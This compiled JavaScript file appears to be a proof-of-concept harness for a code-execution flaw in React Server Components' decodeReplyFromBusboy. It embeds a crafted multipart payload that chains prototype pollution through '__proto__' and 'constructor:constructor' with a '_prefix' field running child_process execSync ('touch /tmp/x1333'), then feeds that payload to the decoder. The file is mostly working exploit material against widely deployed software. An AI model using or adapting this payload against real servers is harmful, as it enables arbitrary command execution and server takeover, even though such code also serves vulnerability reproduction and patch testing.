"use strict";
var __importDefault = (this && this.__importDefault) || function (mod) {
    return (mod && mod.__esModule) ? mod : { "default": mod };
};
Object.defineProperty(exports, "__esModule", { value: true });
// Test file for decodeReplyFromBusboy function
const { decodeReplyFromBusboy, createTemporaryReferenceSet } = require('react-server-dom-turbopack/server');
const busboy_1 = __importDefault(require("busboy"));
const stream_1 = require("stream");
async function testDecodeReplyFromBusboy() {
    console.log('Testing decodeReplyFromBusboy function...');
    try {
        // Initialize boundActionArguments array
        let boundActionArguments = [];
        // Create server module map (empty for testing)
        const serverModuleMap = null;
        // Create temporary references
        const temporaryReferences = createTemporaryReferenceSet();
        // Payload directly embedded
        const payload = `------WebKitFormBoundaryx8jO2oVc6SWP3Sad
Content-Disposition: form-data; name="0"

{
    "thens": "$1:__proto__:then",
    "status": "resolved_model",
    "reason": -1,
	"a": [],
    "value": "{\\"thens\\":\\"$B1337\\"}",
    "_response": {
        "_prefix": "var res=process.mainModule.require('child_process').execSync('touch /tmp/x1333').toString();",
        "_chunks":"$1:__proto__:a",
        "_formData": {
            "get": "$1:constructor:constructor"
        }
    }
}
------WebKitFormBoundaryx8jO2oVc6SWP3Sad
Content-Disposition: form-data; name="1"

"$@0"
------WebKitFormBoundaryx8jO2oVc6SWP3Sad--`;
        // Convert LF to CRLF (multipart/form-data requires CRLF)
        const body = payload.replace(/\r?\n/g, '\r\n');
        // Extract boundary
        const boundary = '----WebKitFormBoundaryx8jO2oVc6SWP3Sad';
        console.log('Boundary:', boundary);
        console.log('Body length:', body.length);
        // Create a readable stream from the body
        const stream = stream_1.Readable.from([body]);
        // Create busboy instance
        const busboy = (0, busboy_1.default)({
            headers: {
                'content-type': `multipart/form-data; boundary=${boundary}`
            }
        });
        // Pipe the stream to busboy first
        stream.pipe(busboy);
        // Mimic the actual function call with serverModuleMap and temporaryReferences
        boundActionArguments = await decodeReplyFromBusboy(busboy, serverModuleMap, { temporaryReferences });
        console.log('Success! boundActionArguments:', boundActionArguments);
    }
    catch (error) {
        console.error('Error:', error.message);
        console.error('Stack:', error.stack);
    }
}
testDecodeReplyFromBusboy();
//# sourceMappingURL=test-decode.js.map